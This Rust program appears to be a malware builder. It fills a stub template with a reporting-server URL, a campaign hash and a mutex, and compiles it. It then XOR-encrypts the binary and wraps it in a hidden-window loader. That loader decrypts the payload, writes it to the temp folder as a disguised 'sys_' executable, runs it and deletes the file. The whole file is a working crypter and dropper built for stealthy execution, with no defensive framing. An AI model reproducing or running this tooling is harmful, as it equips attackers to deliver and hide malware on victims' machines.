use std::fs;
use std::process::Command;
use std::path::Path;
use rand::Rng;
use uuid::Uuid;

fn main() {
    let server = std::env::args().nth(1).unwrap_or_else(|| "http://127.0.0.1:443/api/report".to_string());
    let campaign_hash = &Uuid::new_v4().to_string().replace("-", "")[..16];
    let mutex = Uuid::new_v4().to_string();

    println!("[*] Building stub with hash: {}", campaign_hash);

    let template_path = "../stub/src/main.rs";
    let mut code = fs::read_to_string(template_path).expect("Failed to read stub template");

    let original_code = code.clone();

    code = code.replace("{{SERVER}}", &server);
    code = code.replace("{{CAMPAIGN_HASH}}", campaign_hash);
    code = code.replace("{{MUTEX}}", &mutex);

    fs::write(template_path, &code).expect("Failed to write stub");

    let status = Command::new("cargo")
        .args(["build", "--release", "--manifest-path", "../stub/Cargo.toml"])
        .status()
        .expect("Failed to run cargo build");

    fs::write(template_path, original_code).expect("Failed to revert template");

    if !status.success() {
        println!("[-] Stub build failed");
        return;
    }

    let stub_path = "../stub/target/release/stub.exe";
    if !Path::new(stub_path).exists() {
        println!("[-] Stub executable not found");
        return;
    }

    println!("[*] Reading stub executable...");
    let stub_bytes = fs::read(stub_path).expect("Failed to read stub");
    
    let mut rng = rand::thread_rng();
    let key: u8 = rng.gen_range(1..255);
    
    println!("[*] Encrypting payload with key: 0x{:02X}", key);
    let enc: Vec<u8> = stub_bytes.iter().map(|b| b ^ key).collect();
    
    let mut arr_str = String::new();
    for (i, b) in enc.iter().enumerate() {
        arr_str.push_str(&format!("0x{:02X}", b));
        if i < enc.len() - 1 {
            arr_str.push(',');
        }
    }

    let rand_name = &Uuid::new_v4().to_string().replace("-", "")[..8];

    let loader_code = format!(r#"
#![cfg_attr(not(debug_assertions), windows_subsystem = "windows")]

use std::fs;
use std::process::Command;
use std::env;
use std::path::PathBuf;

static DATA: [u8; {}] = [{}];

fn main() {{
    let key: u8 = 0x{:02X};
    let dec: Vec<u8> = DATA.iter().map(|b| b ^ key).collect();
    
    let mut tmp_path: PathBuf = env::temp_dir();
    tmp_path.push("sys_{}.exe");
    
    if fs::write(&tmp_path, &dec).is_err() {{
        return;
    }}
    
    let _ = Command::new(tmp_path.clone()).spawn();
    
    std::thread::sleep(std::time::Duration::from_secs(5));
    let _ = fs::remove_file(tmp_path);
}}
"#, enc.len(), arr_str, key, rand_name);

    let loader_dir = "../loader";
    let _ = fs::remove_dir_all(loader_dir);
    fs::create_dir_all(format!("{}/src", loader_dir)).unwrap();

    fs::write(format!("{}/Cargo.toml", loader_dir), r#"
[package]
name = "loader"
version = "0.1.0"
edition = "2021"

[profile.release]
opt-level = "z"
lto = true
codegen-units = 1
panic = "abort"
strip = true
"#).unwrap();

    fs::write(format!("{}/src/main.rs", loader_dir), loader_code).unwrap();

    println!("[*] Building packed loader...");
    let status = Command::new("cargo")
        .args(["build", "--release", "--manifest-path", &format!("{}/Cargo.toml", loader_dir)])
        .status()
        .expect("Failed to build loader");

    if status.success() {
        let final_path = format!("{}/target/release/loader.exe", loader_dir);
        println!("[+] Packed successfully: {}", final_path);
    } else {
        println!("[-] Loader build failed");
    }
}
